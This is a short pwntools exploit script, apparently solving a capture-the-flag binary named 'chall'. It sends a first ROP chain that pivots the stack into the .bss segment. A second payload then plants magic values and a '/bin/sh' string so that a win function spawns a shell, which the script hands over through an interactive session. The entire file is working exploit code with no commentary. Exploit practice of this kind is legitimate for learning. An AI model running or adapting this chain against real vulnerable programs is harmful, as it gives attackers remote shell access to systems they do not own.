from pwn import *

context.terminal = "wt.exe -w 0 sp -p kali-linux -- wsl --cd".split() + [os.getcwd()]
context.encoding = "utf-8"

def start(argv=None, *a, local=None, remote=None, debug=None, **kw):
    argv = argv or [exe.path]
    local, remote, debug = local or {}, remote or {}, debug or {}

    if args.LOCAL and args.GDB:
        p = gdb.debug(argv, gdbscript=gdbscript, *a, **debug, **kw)
    elif args.LOCAL:
        p = process(argv, *a, **local, **kw)
    else:
        p = connect(host, port, *a, **remote, **kw)
    if args.GDB and not args.LOCAL:
        pid = int(subprocess.check_output(["pgrep", "chall"]))
        sysroot = f"/proc/{pid}/root"
        attach(pid, gdbscript=gdbscript, sysroot=sysroot, exe="chall", *a, **debug, **kw)

    return p

gdbscript = """
b vuln
c
"""
context.log_level = 'debug'
host, port = args.HOST or "localhost", args.PORT or 1337
exe = context.binary = ELF(args.EXE or "./chall", False)
# libc = ELF("./libc.so.6", False)

p = start()
bss = exe.bss(0x100)
buffer = bss - 0x10
win = 0x00000000004011d7
rbp_win = buffer + 0x100
binsh = buffer + 0x140
chain = flat({
    0x18: 0x000000000040113d,
    0x20: bss,
    0x28: 0x000000000040123e
    }, filler=b'\x00')
p.send(chain)
pause()
chain2 = flat({
    0x10: rbp_win,
    0x18: win,
    (rbp_win-0x40)-buffer: "ezzzkann",
    (rbp_win-0x30)-buffer: rbp_win-0x40,
    (rbp_win-0x28)-buffer: 0xbeefdead, 
    (rbp_win-0x20)-buffer: 0xbabecafe,
    (rbp_win-0x18)-buffer: 0xcafebabe,
    (rbp_win-0x10)-buffer: 0xdeadbeef, 
    (rbp_win-0x08)-buffer: binsh,
    binsh - buffer: b'/bin/sh\0'
    }, filler=b'\x00')
p.send(chain2)
p.interactive()
